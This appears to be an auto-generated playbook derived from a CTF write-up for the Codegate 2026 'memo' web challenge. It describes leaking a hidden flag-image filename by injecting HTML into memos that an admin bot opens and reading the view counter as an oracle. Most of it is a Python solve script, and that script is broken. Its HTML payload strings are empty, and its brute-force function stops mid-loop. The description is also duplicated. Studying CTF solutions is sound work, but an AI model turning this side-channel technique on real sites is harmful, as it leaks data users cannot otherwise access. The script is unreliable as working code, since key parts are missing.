# web/memo

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C4F04E953B52CB8B`
> Repository: CloudTronUSA/codegate2026-writeups
> Original path: web/memo.md
> Source: https://github.com/CloudTronUSA/codegate2026-writeups/blob/03a808133c21b217d4b56d02616ff70ae5d966ab/web/memo.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

This challenge is a web challenge about recovering a secret image that only the admin can access. The application stores images under work/app/src/images/, which includes the flag image. However, it is renamed to random garbage (flag_.png) at build time. Looking at the application, it seems that users can upload memos and have the bot read them. When a memo was opened, the page's js will first load and render the memo as HTML, and then tell the server to increase the visitor count of the page. Furthurmore, I found that the images are accessible by the public as long as we have the exact filename. So the challenge is about finding the correct filename.

## Concept

This challenge is a web challenge about recovering a secret image that only the admin can access. The application stores images under work/app/src/images/, which includes the flag image. However, it is renamed to random garbage (flag_.png) at build time. Looking at the application, it seems that users can upload memos and have the bot read them. When a memo was opened, the page's js will first load and render the memo as HTML, and then tell the server to increase the visitor count of the page. Furthurmore, I found that the images are accessible by the public as long as we have the exact filename. So the challenge is about finding the correct filename.

## Objective

Reproduce the documented solution for web/memo and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Final Solve
- Final Solve (command 2)

## Tools

python, file

## Phases

### exploitation: Final Solve

Run it:

```python
#!/usr/bin/env python3
import argparse
import random
import string
import sys
import time
import urllib3
from pathlib import Path

import requests

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

HEX_DIGITS = "0123456789abcdef"

def rand_text(length: int = 8) -> str:
    chars = string.ascii_lowercase + string.digits
    return "".join(random.choice(chars) for _ in range(length))

class MemoClient:
    def __init__(self, host: str):
        self.host = host
        self.base = f"https://{host}"
        self.session = requests.Session()
        self.session.verify = False
        self.session.headers.update({"User-Agent": "memo2-solver/1.0"})

    def post_json(self, path: str, body: dict, timeout: int = 20) -> dict:
        response = self.session.post(
            self.base + path,
            json=body,
            timeout=timeout,
        )
        response.raise_for_status()
        if not response.text:
            return {}
        return response.json()

    def get_json(self, path: str, timeout: int = 20) -> dict:
        response = self.session.get(self.base + path, timeout=timeout)
        response.raise_for_status()
        if not response.text:
            return {}
        return response.json()

    def register_and_login(self) -> None:
        username = f"<REDACTED_FLAG>"
        password = "p"
        body = {"username": username, "password": password, "name": "x"}
        self.post_json("/api/auth/register", body)
        self.post_json("/api/auth/login", {"username": username, "password": password})

    def create_memo(self, title: str, content: str) -> str:
        self.post_json("/api/memo", {"title": title, "content": content})
        listing = self.get_json("/api/memo")
        for memo in listing.get("data", []):
            if memo.get("title") == title:
                return memo["_id"]
        raise RuntimeError(f"memo not found after create: {title}")

    def share_memo(self, memo_id: str) -> str:
        result = self.post_json(f"/api/memo/{memo_id}/share", {})
        key = result.get("data", {}).get("sharedKey")
        if not key:
            raise RuntimeError(f"share key missing for memo {memo_id}")
        return key

    def get_views(self, memo_id: str) -> int:
        result = self.get_json(f"/api/memo/{memo_id}")
        return int(result["data"]["views"])

    def download_flag_image(self, filename: str, output: Path) -> None:
        response = self.session.get(
            f"{self.base}/api/image/?filename={filename}",
            timeout=20,
        )
        response.raise_for_status()
        output.write_bytes(response.content)

class BotClient:
    def __init__(self, bot_host: str):
        self.bot_host = bot_host
        self.base = f"http://{bot_host}:5000"
        self.session = requests.Session()
        self.session.headers.update({"User-Agent": "memo2-solver/1.0"})

    def report(self, url: str, timeout: int = 20) -> None:
        response = self.session.post(
            self.base + "/report",
            json={"url": url},
            timeout=timeout,
        )
        response.raise_for_status()

def make_grouped_content(prefix: str, subset: list[str], nonce: str) -> str:
    candidates = "".join(
        f''
        for digit in subset
    )
    filler_count = 128 - len(subset)
    fillers = "".join(
        f''
        for i in range(filler_count)
    )
    return candidates + fillers

def make_verify_content(prefix: str, nonce: str) -> str:
    candidate = f''
    fillers = "".join(
        f''
        for i in range(127)
    )
    return candidate + fillers

def create_shared_memo(client: MemoClient, content: str) -> tuple[str, str]:
    title = f"<REDACTED_FLAG>"
    memo_id = client.create_memo(title, content)
    key = client.share_memo(memo_id)
    return memo_id, key

def run_oracle(
    memo_client: MemoClient,
    bot_client: BotClient,
    content: str,
    reports: int,
    wait_seconds: float,
) -> bool:
    memo_id, key = create_shared_memo(memo_client, content)
    url = f"https://nginx/memo/shared?key={key}"
    for _ in range(reports):
        bot_client.report(url)
        time.sleep(1.2)
    time.sleep(wait_seconds)
    return memo_client.get_views(memo_id) > 0

def extract_suffix(
    memo_client: MemoClient,
    bot_client: BotClient,
    grouped_reports: int,
    verify_reports: int,
    grouped_wait: float,
    verify_wait: float,
    start_prefix: str = "",
) -> str:
    prefix = start_prefix
    for _ in range(len(start_prefix), 16):
        candidates = list(HEX_DIGITS)
        while len(candidates) > 1:
            half = len(candidates) // 2
            subset = candidates[:half]
            content = make_grouped_content(prefix, subset, rand_text(8))
```

### exploitation: Final Solve (command 2)

Run it:

```bash
python3 ./solve.py
```

## Source

- Repository: `CloudTronUSA/codegate2026-writeups`
- Path: `web/memo.md`
- Commit: `03a808133c21b217d4b56d02616ff70ae5d966ab`
- URL: https://github.com/CloudTronUSA/codegate2026-writeups/blob/03a808133c21b217d4b56d02616ff70ae5d966ab/web/memo.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
